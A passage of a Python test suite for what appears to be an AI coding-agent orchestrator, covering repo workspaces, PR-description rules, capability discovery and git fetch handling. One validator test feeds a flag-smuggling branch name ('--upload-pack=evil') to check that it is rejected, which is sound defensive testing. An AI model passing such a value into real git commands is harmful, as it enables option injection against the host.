        self.assertEqual([], sorted(names - set(snapshot.EXPORTED) - snapshot.RUNTIME),
                         "classify each new store in snapshot.EXPORTED or snapshot.RUNTIME")
        self.assertEqual(set(), set(snapshot.EXPORTED) & snapshot.RUNTIME)

    def test_every_exported_store_names_a_real_section(self):
        import snapshot
        self.assertLessEqual(set(snapshot.EXPORTED.values()), set(snapshot.SECTIONS))


class KnowledgeRoundTripTests(unittest.TestCase):
    """Chunks OVERLAP, so rebuilding a doc by joining them grew it on every profile round-trip."""

    def setUp(self):
        self._embed = gateway.embed
        gateway.embed = lambda *a, **k: None
        self.addCleanup(setattr, gateway, "embed", self._embed)

    TEXT = ("Paragraph one.\n\n" + "word " * 400 + "\n\nThird.\n\n") * 4

    def test_a_doc_exports_its_original_text(self):
        knowledge.add_document("t", self.TEXT, "paste")
        self.assertEqual(knowledge.export_docs()[-1]["text"], self.TEXT.strip())

    def test_a_pre_text_doc_is_rejoined_without_its_overlaps(self):
        norm = "\n\n".join(p.strip() for p in re.split(r"\n\s*\n", self.TEXT) if p.strip())
        self.assertEqual(knowledge._rejoin(knowledge._chunk(self.TEXT)), norm)
        hard = "x" * 3000 + "\n\ntail"
        self.assertEqual(knowledge._rejoin(knowledge._chunk(hard)), hard)


class RepoScopeNoteTests(unittest.TestCase):
    """A repo-mode run's only anchor to the correct repo is its cwd, and a weak/local model
    can `cd` itself into an unrelated repo it recognizes instead of trusting that cwd
    (observed: a local-model worker run on 'chordelia' wandered into a different registered
    repo mid-task). The note states the repo + cwd explicitly so the model has nothing to
    infer or second-guess."""

    def test_states_repo_and_cwd(self):
        note = engine._repo_scope_note("chordelia", "/tmp/workspaces/w1")
        self.assertIn("chordelia", note)
        self.assertIn("/tmp/workspaces/w1", note)

    def test_none_without_repo(self):
        self.assertIsNone(engine._repo_scope_note(None, "/tmp/workspaces/w1"))

    def test_none_without_cwd(self):
        self.assertIsNone(engine._repo_scope_note("chordelia", None))


class PrBodyContractTests(unittest.TestCase):
    """A PR description is written by the CAPABILITY (its own instructions may run `gh pr
    create`) and re-edited by every post-PR fix round, so `intents.pr_copy`'s bounded body is
    not the only writer and nothing told any of them what a description is for. Measured on
    webapp#565: a 2.1k-char body reached ~9k over three review-fix rounds, each appending a
    section about the ROUND ("Review findings addressed (`c3f46d1b`)", "Drive-by CI fix",
    "Other deviations from the issue") — a reviewer opening the diff got a changelog of Otto's
    own attempts. Three places had to change together: the note, its wiring, and the two texts
    that ASK for the append."""

    def test_the_rule_names_what_a_description_is_not(self):
        note = engine._pr_body_note("webapp", "/tmp/workspaces/w1")
        low = note.lower()
        self.assertIn("describes the change as it stands", low)
        # The three shapes actually observed on #565, each forbidden by name.
        self.assertIn("commit-by-commit", low)
        self.assertIn("review findings addressed", low)
        self.assertIn("methodology", low)
        # Editing in place is the sanctioned move; appending is the forbidden one.
        self.assertIn("in place", low)
        self.assertIn("never append", low)

    def test_only_repo_mode_gets_it(self):
        # A run with no provisioned clone opens no PR — same gate as _repo_scope_note.
        self.assertIsNone(engine._pr_body_note(None, "/tmp/workspaces/w1"))
        self.assertIsNone(engine._pr_body_note("webapp", None))

    def test_a_repo_mode_run_actually_CARRIES_it(self):
        # The load-bearing half: a note nobody injects is dead text. Every fix round runs
        # through this same seam (run_capability -> run_attempt with cwd+repo), so wiring it
        # here is what reaches rounds 1..N as well as the first attempt.
        seen = {}
        cap = registry.Capability("agent", "sre-minion", "implements a ticket")
        cap.risk = "write"
        orig = engine._claude
        try:
            def fake(prompt, **kw):
                seen["sys"] = kw.get("system_context") or ""
                return {"result": "ok", "cost": 0, "session_id": "s"}
            engine._claude = fake
            engine.run_attempt("move the docs", cap, repo="webapp", cwd="/tmp/workspaces/w1",
                               recall=False, wid="wf-prbody")
        finally:
            engine._claude = orig
        self.assertIn("PULL-REQUEST DESCRIPTION", seen.get("sys", ""))

    def test_a_non_repo_run_does_not(self):
        seen = {}
        cap = registry.Capability("agent", "sre-minion", "implements a ticket")
        cap.risk = "write"
        orig = engine._claude
        try:
            def fake(prompt, **kw):
                seen["sys"] = kw.get("system_context") or ""
                return {"result": "ok", "cost": 0, "session_id": "s"}
            engine._claude = fake
            engine.run_attempt("what does this do?", cap, recall=False, wid="wf-noprbody")
        finally:
            engine._claude = orig
        self.assertNotIn("PULL-REQUEST DESCRIPTION", seen.get("sys", ""))

    def test_both_fix_rounds_counter_the_finding_they_are_handed(self):
        # The critique is concatenated with model-written findings that have been observed
        # asking for exactly this ("update the PR description (`gh pr edit 565`) (append a
        # section, don't wipe the existing description)"). A note in the system context is not
        # enough on its own — the immediate instruction has to contradict it.
        #
        # Both rounds are ONE loop since issue #58, so the order below is shared and this reads
        # it once — but what each loop actually SENDS is `fix_lead + _FIX_ORDER + critique`, and
        # a spec that stopped concatenating the shared half would leave this passing. Hence the
        # second half: every loop's critique is rebuilt here exactly as the loop builds it.
        import wf_postpr
        self.assertIn("do NOT open a new PR", wf_postpr._FIX_ORDER)
        self.assertIn("append", wf_postpr._FIX_ORDER, "the fix order does not forbid appending")
        self.assertIn("PR description", wf_postpr._FIX_ORDER,
                      "the fix order does not name the description")
        src = inspect.getsource(wf_postpr.PostPrMixin._run_fix_loop)
        self.assertIn('spec["fix_lead"] + _FIX_ORDER', src,
                      "the fix round no longer sends the shared order with its own lead")
        for kind, spec in wf_postpr._LOOPS.items():
            self.assertTrue(spec["fix_lead"].endswith("Address them, ")
                            or spec["fix_lead"].endswith("Address these findings, "),
                            f"{kind}'s lead must hand straight over to the shared order")

    def test_the_reviewer_may_not_raise_the_finding_at_all(self):
        # Upstream of the fix round: judge_review folds the reviewer's findings VERBATIM into
        # the next round, so a "please extend the PR description" finding becomes an order.
        req = engine.review_request("https://github.com/o/r/pull/1", "r", "do the thing").lower()
        self.assertIn("pr description is not a deliverable", req)
        self.assertIn("never raise a finding", req)
        self.assertIn("extended", req)


class RepoSourceNoteTests(unittest.TestCase):
    """The non-repo-mode counterpart: a READ run has Bash but no cwd anchor, so it finds a repo by
    listing a parent directory. On 2026-07-30 that picked `~/repositories/infra3` — a scratch clone
    six days stale — and answered that prod-a vLLM does not exist. The note names the canonical
    checkouts and forbids concluding absence from a local tree."""

    def setUp(self):
        self._orig = engine.registry.projects
        engine.registry.projects = lambda: ["/home/u/repositories/infra", "/home/u/repositories/webapp"]

    def tearDown(self):
        engine.registry.projects = self._orig

    def test_lists_the_registered_checkouts(self):
        note = engine._repo_source_note()
        self.assertIn("/home/u/repositories/infra", note)
        self.assertIn("/home/u/repositories/webapp", note)
        self.assertIn("origin/HEAD", note)               # and how to check the real default branch

    def test_names_no_repo_it_was_not_given(self):
        """The sibling-clone trap is described by SHAPE, not by example: the ONLY repo names in the
        note come from `registry.projects()`. A hardcoded `infra2`/`infra3` was both wrong for
        anyone else's checkouts and a code change away from every new repo."""
        note = engine._repo_source_note()
        for stray in ("infra2", "infra3", "chordelia", "webapp2"):
            self.assertNotIn(stray, note)
        engine.registry.projects = lambda: ["/srv/code/widget"]
        self.assertIn("/srv/code/widget", engine._repo_source_note())
        self.assertNotIn("infra", engine._repo_source_note())

    def test_silent_in_repo_mode(self):
        """`_repo_scope_note` already pins a repo-mode run to ONE clone — two notes about which
        repo to read would contradict each other."""
        self.assertIsNone(engine._repo_source_note("infra", "/tmp/workspaces/w1"))
        self.assertIsNotNone(engine._repo_source_note("infra", None))

    def test_none_without_registered_projects(self):
        engine.registry.projects = lambda: []
        self.assertIsNone(engine._repo_source_note())


class ProjectCapabilityTests(unittest.TestCase):
    """Importing skills/agents from an external repo's `.claude/` dir (Option B)."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = os.path.join(self.tmp.name, "aws-cost-report")
        sk = os.path.join(self.repo, ".claude", "skills", "aws-cost-report")
        ag = os.path.join(self.repo, ".claude", "agents")
        os.makedirs(sk); os.makedirs(ag)
        with open(os.path.join(sk, "SKILL.md"), "w") as f:
            f.write("---\nname: aws-cost-report\ndescription: report on costs\n---\nbody")
        with open(os.path.join(ag, "finops.md"), "w") as f:
            f.write("---\nname: finops\ndescription: investigate cost anomalies\n---\nbody")
        with open(os.path.join(self.repo, ".mcp.json"), "w") as f:
            json.dump({"mcpServers": {"aws-cost-explorer": {"command": "uvx", "args": ["x"]}}}, f)
        self._orig = registry.PROJECTS_FILE
        registry.PROJECTS_FILE = os.path.join(self.tmp.name, "projects.json")
        registry.save_projects([self.repo])

    def tearDown(self):
        registry.PROJECTS_FILE = self._orig
        self.tmp.cleanup()

    def test_discovery_namespaces_and_tags_cwd(self):
        caps = {c.name: c for c in registry.load() if c.source == "project"}
        self.assertIn("aws-cost-report:aws-cost-report", caps)
        self.assertIn("aws-cost-report:finops", caps)
        skill = caps["aws-cost-report:aws-cost-report"]
        self.assertEqual(skill.invoke_name, "aws-cost-report")
        self.assertEqual(skill.cwd, self.repo)
        self.assertEqual(skill.mcp_config, os.path.join(self.repo, ".mcp.json"))

    def test_invocation_uses_bare_name(self):
        skill = next(c for c in registry.load() if c.name == "aws-cost-report:aws-cost-report")
        self.assertEqual(engine._invocation(skill, "go"), "/aws-cost-report go")
        agent = next(c for c in registry.load() if c.name == "aws-cost-report:finops")
        self.assertIn("finops subagent", engine._invocation(agent, "go"))

    def test_effective_mcp_merges_repo_servers(self):
        skill = next(c for c in registry.load() if c.name == "aws-cost-report:aws-cost-report")
        path, tools = engine._effective_mcp(skill, None)
        self.assertEqual(tools, ["mcp__aws-cost-explorer"])
        with open(path) as f:
            self.assertIn("aws-cost-explorer", json.load(f)["mcpServers"])

    def test_effective_mcp_noop_for_plain_cap(self):
        plain = registry.Capability("skill", "board-status", "desc")
        self.assertEqual(engine._effective_mcp(plain, None), (None, []))

    def test_add_remove_project_roundtrip(self):
        registry.save_projects([])
        p = registry.add_project(self.repo)
        self.assertEqual(p, self.repo)
        self.assertIn(self.repo, registry.projects())
        registry.remove_project(self.repo)
        self.assertNotIn(self.repo, registry.projects())


class WorkspaceTests(unittest.TestCase):
    """Isolated repo workspaces (issue #57) — pure helpers + the allowlist guard."""

    def setUp(self):
        import workspace
        self.ws = workspace
        self._orig = workspace.registry.PROJECTS_FILE

    def tearDown(self):
        self.ws.registry.PROJECTS_FILE = self._orig

    def test_branch_name_is_ref_safe(self):
        self.assertEqual(self.ws.branch_name("web-abc/123"), "otto/web-abc-123")
        self.assertEqual(self.ws.branch_name(""), "otto/run")

    def test_is_github_only_true_for_github_remotes(self):
        self.assertTrue(self.ws._is_github("git@github.com:o/r.git"))
        self.assertTrue(self.ws._is_github("https://github.com/o/r"))
        self.assertFalse(self.ws._is_github("/local/path"))
        self.assertFalse(self.ws._is_github(""))

    def test_resolve_only_returns_allowlisted_git_repos(self):
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        repo = os.path.join(tmp, "myrepo")
        os.makedirs(os.path.join(repo, ".git"))         # a git working tree (no real history needed)
        not_git = os.path.join(tmp, "plain")
        os.makedirs(not_git)
        self.ws.registry.PROJECTS_FILE = os.path.join(tmp, "projects.json")
        self.ws.registry.save_projects([repo, not_git])
        self.assertIsNotNone(self.ws.resolve("myrepo"))           # by name
        self.assertIsNotNone(self.ws.resolve(repo))               # by absolute path
        self.assertIsNone(self.ws.resolve("plain"))               # registered but not a git repo
        self.assertIsNone(self.ws.resolve("not-registered"))      # not allowlisted at all
        self.assertIsNone(self.ws.resolve(""))

    # --- approved-plan PR comment ------------------------------------------------------------
    def test_plan_comment_body_records_the_plan_as_a_point_in_time_approval(self):
        body = self.ws.plan_comment_body("web-abc", "1. bump the chart\n2. apply",
                                 request="bump api-service", cap="general worker", when="2026-08-14")
        self.assertIn("<!-- otto-plan:web-abc -->", body)   # own-artifact marker, delivery convention
        self.assertIn("1. bump the chart", body)
        self.assertIn("bump api-service", body)
        self.assertIn("general worker", body)
        # It describes what was APPROVED, not what the diff became — a reviewer must not read it
        # as a changelog of the PR it sits in.
        self.assertIn("before execution", body)
        self.assertIn("not maintained after the run", body)

    def _fake_gh(self, existing="", comment_rc=0):
        """Stand in for `_run`, recording argv. `existing` is what `gh pr view` reports as the
        PR's current comment bodies."""
        calls = []

        def run(args, cwd=None, timeout=600):
            calls.append(args)
            if args[:3] == ["gh", "pr", "view"]:
                return 0, existing, ""
            if args[:3] == ["gh", "pr", "comment"]:
                return comment_rc, "", "" if comment_rc == 0 else "gh: bad credentials"
            return 0, "", ""
        return run, calls

    def test_post_plan_comments_the_plan_and_writes_nothing_to_the_clone(self):
        tmp = tempfile.mkdtemp(prefix="otto-spec-")
        run, calls = self._fake_gh()
        orig, self.ws._run = self.ws._run, run
        try:
            self.assertTrue(self.ws.post_plan(tmp, "https://github.com/o/r/pull/9", "r1",
                                              "1. a real plan", request="do it"))
        finally:
            self.ws._run = orig
        posted = [c for c in calls if c[:3] == ["gh", "pr", "comment"]]
        self.assertEqual(1, len(posted))
        self.assertIn("1. a real plan", posted[0][-1])
        self.assertIn("<!-- otto-plan:r1 -->", posted[0][-1])
        self.assertEqual([], os.listdir(tmp))    # the target repo's tree is never touched

    def test_post_plan_declines_an_empty_plan_no_pr_and_a_disabled_flag(self):
        tmp = tempfile.mkdtemp(prefix="otto-spec-")
        run, calls = self._fake_gh()
        orig, self.ws._run = self.ws._run, run
        pr = "https://github.com/o/r/pull/9"
        try:
            self.assertFalse(self.ws.post_plan(tmp, pr, "r1", ""))
            self.assertFalse(self.ws.post_plan(tmp, pr, "r1", "   \n "))
            self.assertFalse(self.ws.post_plan(tmp, pr, "r1", None))
            self.assertFalse(self.ws.post_plan(tmp, None, "r1", "1. a real plan"))  # no PR opened
            with mock.patch.dict(os.environ, {"OTTO_PLAN_COMMENT": "0"}):
                self.assertFalse(self.ws.post_plan(tmp, pr, "r1", "1. a real plan"))
        finally:
            self.ws._run = orig
        self.assertEqual([], calls)              # nothing even asks GitHub

    def test_the_plan_comment_switch_is_read_at_post_time(self):
        """It is a RUNTIME setting (Admin -> Approval gate), so the toggle has to reach a worker
        that is already up. Captured into a module constant at import - which is how it started -
        the switch is stuck at whatever the process booted with and the Admin control silently
        does nothing until a restart nobody knows to do."""
        src = open("workspace.py", encoding="utf-8").read()
        self.assertNotRegex(src, r"(?m)^PLAN_COMMENT\s*=",
                            "the plan-comment switch is an import-time constant again")
        i = src.index("def post_plan(")
        self.assertIn('config.setting("plan_comment")', src[i:i + 900],
                      "post_plan no longer reads the runtime setting")
        self.assertIn("plan_comment", config._SETTING_SPECS,
                      "the setting is gone from the spec, so Admin cannot render it")

    def test_post_plan_is_idempotent_across_qa_and_review_rounds(self):
        """`finalize` runs again for every QA/review fix round against the same PR — without the
        marker check each round posts the same plan again into a human's notifications."""
        tmp = tempfile.mkdtemp(prefix="otto-spec-")
        body = self.ws.plan_comment_body("r1", "1. a real plan")
        run, calls = self._fake_gh(existing=body)
        orig, self.ws._run = self.ws._run, run
        try:
            self.assertFalse(self.ws.post_plan(tmp, "https://github.com/o/r/pull/9", "r1",
                                               "1. a real plan"))
        finally:
            self.ws._run = orig
        self.assertEqual([], [c for c in calls if c[:3] == ["gh", "pr", "comment"]])

    def test_post_plan_survives_a_failing_gh(self):
        """The work is already pushed by the time the plan is posted — a broken `gh` must cost
        the courtesy comment, never the run."""
        tmp = tempfile.mkdtemp(prefix="otto-spec-")
        run, _ = self._fake_gh(comment_rc=1)
        orig, self.ws._run = self.ws._run, run
        try:
            self.assertFalse(self.ws.post_plan(tmp, "https://github.com/o/r/pull/9", "r1",
                                               "1. a real plan"))
        finally:
            self.ws._run = orig

    def test_post_plan_does_not_repost_when_gh_cannot_say(self):
        """An unreadable comment list is ambiguous. Posting would duplicate on every later
        round, so ambiguity fails toward silence."""
        tmp = tempfile.mkdtemp(prefix="otto-spec-")
        calls = []

        def run(args, cwd=None, timeout=600):
            calls.append(args)
            return 1, "", "gh: could not read comments"
        orig, self.ws._run = self.ws._run, run
        try:
            self.assertFalse(self.ws.post_plan(tmp, "https://github.com/o/r/pull/9", "r1",
                                               "1. a real plan"))
        finally:
            self.ws._run = orig
        self.assertEqual([], [c for c in calls if c[:3] == ["gh", "pr", "comment"]])

    # --- clone base + agent-managed git (repo-mode) -----------------------------------------
    def _git_repo(self, tmp):
        """A real git repo on `main` with a `feature` branch that carries extra work."""
        repo = os.path.join(tmp, "src")
        os.makedirs(repo)
        def g(*a):
            subprocess.run(["git", "-C", repo, *a], check=True,
                           capture_output=True, text=True)
        subprocess.run(["git", "init", "-q", "-b", "main", repo], check=True,
                       capture_output=True, text=True)
        g("config", "user.email", "t@t"); g("config", "user.name", "t")
        with open(os.path.join(repo, "base.txt"), "w") as f:
            f.write("base\n")
        g("add", "-A"); g("commit", "-qm", "base")
        g("checkout", "-qb", "feature")
        with open(os.path.join(repo, "feature.txt"), "w") as f:
            f.write("wip\n")
        g("add", "-A"); g("commit", "-qm", "feature work")
        return repo

    def _register(self, tmp, repo):
        self.ws.registry.PROJECTS_FILE = os.path.join(tmp, "projects.json")
        self.ws.registry.save_projects([repo])

    def test_valid_branch_accepts_ordinary_names(self):
        self.assertTrue(self.ws.valid_branch("otto/web-orig1"))
        self.assertTrue(self.ws.valid_branch("claude-md-secrets-convention"))
        self.assertTrue(self.ws.valid_branch("22"))

    def test_valid_branch_rejects_flag_smuggling_and_unsafe_refs(self):
        # `branch` can arrive from client-supplied chat state (/api/continue's git_branch) —
        # must never be mistakable for a git option or an unsafe ref.
        self.assertFalse(self.ws.valid_branch("--upload-pack=evil"))
        self.assertFalse(self.ws.valid_branch("-x"))
        self.assertFalse(self.ws.valid_branch("foo..bar"))
        self.assertFalse(self.ws.valid_branch("foo.lock"))
        self.assertFalse(self.ws.valid_branch(""))
        self.assertFalse(self.ws.valid_branch(None))

    def test_default_branch_ignores_current_checkout(self):
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)              # left checked out on `feature`
        self.assertEqual(self.ws._current_branch(repo), "feature")
        self.assertEqual(self.ws._default_branch(repo), "main")

    def test_provision_clones_default_branch_not_current(self):
        # The live checkout being parked on a feature branch must NOT leak into the isolated
        # clone — otherwise the workspace inherits unrelated work as its base (the bug that made
        # a real run report "no changes to push" while a PR already existed).
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-test-1")
        self.assertEqual(info["branch"], "otto/wf-test-1")
        self.assertTrue(os.path.isfile(os.path.join(info["path"], "base.txt")))
        # feature branch's work must be ABSENT — the clone starts from the default branch
        self.assertFalse(os.path.isfile(os.path.join(info["path"], "feature.txt")))

    def test_every_clone_has_a_git_ignored_scratch_dir(self):
        # QA built its test page under /tmp and the session refused the teardown, so a layout
        # claim a headless browser could measure went INCONCLUSIVE (gh-issue-66, -68).
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-test-scratch")
        scratch = os.path.join(info["path"], self.ws.SCRATCH_DIR)
        self.assertTrue(os.path.isdir(scratch))
        with open(os.path.join(scratch, "page.html"), "w") as f:
            f.write("<p>x</p>")
        # Never shows as residue, never committed, no tracked file touched.
        self.assertFalse(self.ws._dirty(info["path"]))
        import subprocess
        tracked = subprocess.run(["git", "-C", info["path"], "status", "--porcelain",
                                  "--ignored=no"], capture_output=True, text=True).stdout
        self.assertEqual(tracked, "")
        with open(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                               "capabilities", "bundled", "qa-tester.md")) as f:
            cap = f.read()
        self.assertIn(self.ws.SCRATCH_DIR, cap)
        # gh-issue-117: a probe garbled by its own command was reported as "no usable result".
        self.assertIn("A check whose output you lost is rerun, never reported.", cap)

    def test_a_needs_human_row_keeps_its_cause(self):
        # finalize_terminal was handed the reason only: a merge_failed row said nothing else.
        from test_support import workflow_src
        src = workflow_src()
        i = src.index('"reason": self._needs_human["reason"],')
        self.assertIn('"detail": self._needs_human.get("detail", "")', src[i:i + 300])
        for loop in ("review", "qa"):
            self.assertIn(f'self._needs_human = self._loop_blocked("{loop}", {loop})', src)
        from wf_postpr import PostPrMixin
        self.assertEqual(PostPrMixin._loop_blocked("qa", {"state": "inconclusive", "critique": "c"}),
                         {"reason": "qa_inconclusive", "detail": "c"})

    # --- staleness: a registered checkout is only as current as the user's last pull ------------
    def _git_repo_with_remote(self, tmp):
        """A registered checkout whose local `main` is BEHIND its remote — the real situation on
        the live install (`infra`'s local master was 8 commits behind origin/master).

        Returns (checkout, bare). `behind.txt` exists only on the remote's tip."""
        bare = os.path.join(tmp, "remote.git")
        subprocess.run(["git", "init", "-q", "--bare", "-b", "main", bare], check=True,
                       capture_output=True, text=True)

        def g(repo, *a):
            subprocess.run(["git", "-C", repo, *a], check=True, capture_output=True, text=True)

        seed = os.path.join(tmp, "seed")
        subprocess.run(["git", "clone", "-q", bare, seed], check=True, capture_output=True, text=True)
        g(seed, "config", "user.email", "t@t"); g(seed, "config", "user.name", "t")
        with open(os.path.join(seed, "base.txt"), "w") as f:
            f.write("base\n")
        g(seed, "add", "-A"); g(seed, "commit", "-qm", "base"); g(seed, "push", "-q", "origin", "main")

        checkout = os.path.join(tmp, "src")            # what gets registered in projects.json
        subprocess.run(["git", "clone", "-q", bare, checkout], check=True,
                       capture_output=True, text=True)

        # the remote moves on; `checkout` is now behind and doesn't know it
        with open(os.path.join(seed, "behind.txt"), "w") as f:
            f.write("landed after the checkout was cloned\n")
        g(seed, "add", "-A"); g(seed, "commit", "-qm", "later work")
        g(seed, "push", "-q", "origin", "main")
        return checkout, bare

    def test_refresh_repos_updates_remote_refs_without_touching_the_worktree(self):
        """`_repo_source_note` tells a run to trust `origin/HEAD` over the working tree — but in a
        stale clone `origin/HEAD` lies just as confidently, so the refs must be refreshed first.
        Critically this is a FETCH: the user's working tree and current branch are untouched."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        checkout, _ = self._git_repo_with_remote(tmp)
        self._register(tmp, checkout)

        def show(*a):
            return subprocess.run(["git", "-C", checkout, *a], capture_output=True,
                                  text=True).stdout.strip()
        stale = show("rev-parse", "origin/main")
        # a fresh clone has no FETCH_HEAD at all — "never fetched" counts as due
        self.assertIsNone(self.ws._last_fetch_age_s(checkout))
        with open(os.path.join(checkout, "scratch.txt"), "w") as f:
            f.write("uncommitted work the user left behind\n")

        self.assertEqual(self.ws.refresh_repos(), ["src"])
        self.assertNotEqual(show("rev-parse", "origin/main"), stale)          # refs moved forward
        self.assertEqual(show("rev-parse", "HEAD"), show("rev-parse", "main"))  # local branch didn't
        self.assertFalse(os.path.isfile(os.path.join(checkout, "behind.txt")))  # worktree untouched
        self.assertTrue(os.path.isfile(os.path.join(checkout, "scratch.txt")))  # ... and preserved

    def test_refresh_repos_skips_a_recently_fetched_checkout(self):
        """The window is what keeps this off the hot path: the common case must cost nothing."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        checkout, _ = self._git_repo_with_remote(tmp)
        self._register(tmp, checkout)
        open(os.path.join(checkout, ".git", "FETCH_HEAD"), "a").close()   # fetched just now
        self.assertEqual(self.ws.refresh_repos(), [])
        self.assertEqual(self.ws.refresh_repos(max_age_s=0), [])          # 0 disables entirely

    def test_refresh_repos_fetches_every_due_checkout_at_once(self):
        """A new chat waits for this before its model starts, so ten repos one after the other
        were 15s of nothing. The barrier breaks unless all of them are in flight together."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        names = ["c", "a", "raises", "b", "fails"]
        for n in names:
            os.makedirs(os.path.join(tmp, n, ".git"))
        self.ws.registry.PROJECTS_FILE = os.path.join(tmp, "projects.json")
        self.ws.registry.save_projects([os.path.join(tmp, n) for n in names])
        together, runs, real = threading.Barrier(len(names)), [], self.ws._run

        def run(args, cwd=None, timeout=600):
            if "fetch" not in args:
                return real(args, cwd=cwd, timeout=timeout)
            runs.append(ui.current_run())
            together.wait(timeout=30)
            name = os.path.basename(args[2])
            if name == "raises":
                raise ValueError("boom")
            return (1, "", "offline") if name == "fails" else (0, "", "")
        token = ui._WID.set("web-refresh")
        self.addCleanup(ui._WID.reset, token)
        with mock.patch.object(self.ws, "_run", run):
            self.assertEqual(self.ws.refresh_repos(), ["c", "a", "b"])   # registration order
        self.assertEqual(runs, ["web-refresh"] * len(names), "a worker thread lost the run's id")

    def test_refresh_repos_is_never_fatal(self):
        """Offline / auth-prompting / black-holed remote must degrade to the old staleness, not
        fail the run."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = os.path.join(tmp, "broken")
        os.makedirs(os.path.join(repo, ".git"))          # looks like a checkout, isn't a real one
        self._register(tmp, repo)
        self.assertEqual(self.ws.refresh_repos(), [])    # traced + skipped, no exception

    def test_provision_bases_the_clone_on_the_remote_tip_not_the_stale_local_branch(self):
        """The clone comes from the LOCAL path (fast, offline), so its base used to be the user's
        possibly-stale local branch tip — every repo-mode PR cut from old code, producing phantom
        conflicts and a diff re-doing work already on master."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        checkout, _ = self._git_repo_with_remote(tmp)
        self._register(tmp, checkout)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)

        # the registered checkout genuinely does NOT have the later commit
        self.assertFalse(os.path.isfile(os.path.join(checkout, "behind.txt")))
        info = self.ws.provision("src", "wf-stale-1")
        self.assertTrue(os.path.isfile(os.path.join(info["path"], "base.txt")))
        self.assertTrue(os.path.isfile(os.path.join(info["path"], "behind.txt")),
                        "clone base must be the remote's default tip, not the local branch")

    def test_provision_still_works_when_the_remote_is_unreachable(self):
        """Cloning from the local path exists so repo-mode works offline — the base refresh must
        not turn a working offline run into a hard failure."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        checkout, bare = self._git_repo_with_remote(tmp)
        self._register(tmp, checkout)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        shutil.rmtree(bare)                                   # remote gone
        info = self.ws.provision("src", "wf-offline-1")
        self.assertEqual(info["branch"], "otto/wf-offline-1")
        self.assertTrue(os.path.isfile(os.path.join(info["path"], "base.txt")))   # local base kept

    def test_every_provisioned_tree_has_a_merge_base_with_its_base_branch(self):
        """A local-path clone ignores `--depth`, but a `fetch --depth 1` grafted the PR branch's
        tip in as a parentless root, so a QA round could not `git diff main...HEAD` ("no merge
        base") and went inconclusive on a clean PR (gh-issue-74). Both doors: a fresh run, and a
        from_branch re-provision of the branch that run pushed."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        checkout, bare = self._git_repo_with_remote(tmp)
        self._register(tmp, checkout)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)

        def git(path, *a):
            return subprocess.run(["git", "-C", path, *a], capture_output=True, text=True)

        info = self.ws.provision("src", "wf-mb-1")
        git(info["path"], "config", "user.email", "t@t"); git(info["path"], "config", "user.name", "t")
        for i in range(2):
            with open(os.path.join(info["path"], f"pr{i}.txt"), "w") as f:
                f.write("pr work\n")
            git(info["path"], "add", "-A"); git(info["path"], "commit", "-qm", f"pr {i}")
        self.assertEqual(git(info["path"], "push", "-q", "origin", info["branch"]).returncode, 0)
        self.assertEqual(git(info["path"], "merge-base", "HEAD", "origin/main").returncode, 0)

        again = self.ws.provision("src", "wf-mb-1-qa0", from_branch=True, branch=info["branch"])
        self.assertEqual(again["base"], "main")
        mb = git(again["path"], "merge-base", "HEAD", "origin/main")
        self.assertEqual(mb.returncode, 0, "a re-provisioned PR branch must diff against its base")
        diff = git(again["path"], "diff", "--name-only", "origin/main...HEAD").stdout.split()
        self.assertEqual(sorted(diff), ["pr0.txt", "pr1.txt"])

    def _pr_off_the_old_base(self, tmp):
        """Push `feat` forked BEFORE main's last commit — main has moved past the PR's base."""
        seed = os.path.join(tmp, "seed")

        def g(*a):
            subprocess.run(["git", "-C", seed, *a], check=True, capture_output=True, text=True)
        g("checkout", "-qb", "feat", "HEAD~1")
        with open(os.path.join(seed, "pr.txt"), "w") as f:
            f.write("pr work\n")
        g("add", "-A"); g("commit", "-qm", "pr"); g("push", "-q", "origin", "feat")

    def _ws_root(self, tmp):
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)

    def test_a_shallow_managed_source_is_deepened_to_the_merge_base(self):
        """A repo registered by URL is a depth-1 managed clone, and cloning a SHALLOW source
        honours depth — the default tip stays a parentless graft a plain fetch never deepens."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        _, bare = self._git_repo_with_remote(tmp)
        self._pr_off_the_old_base(tmp)
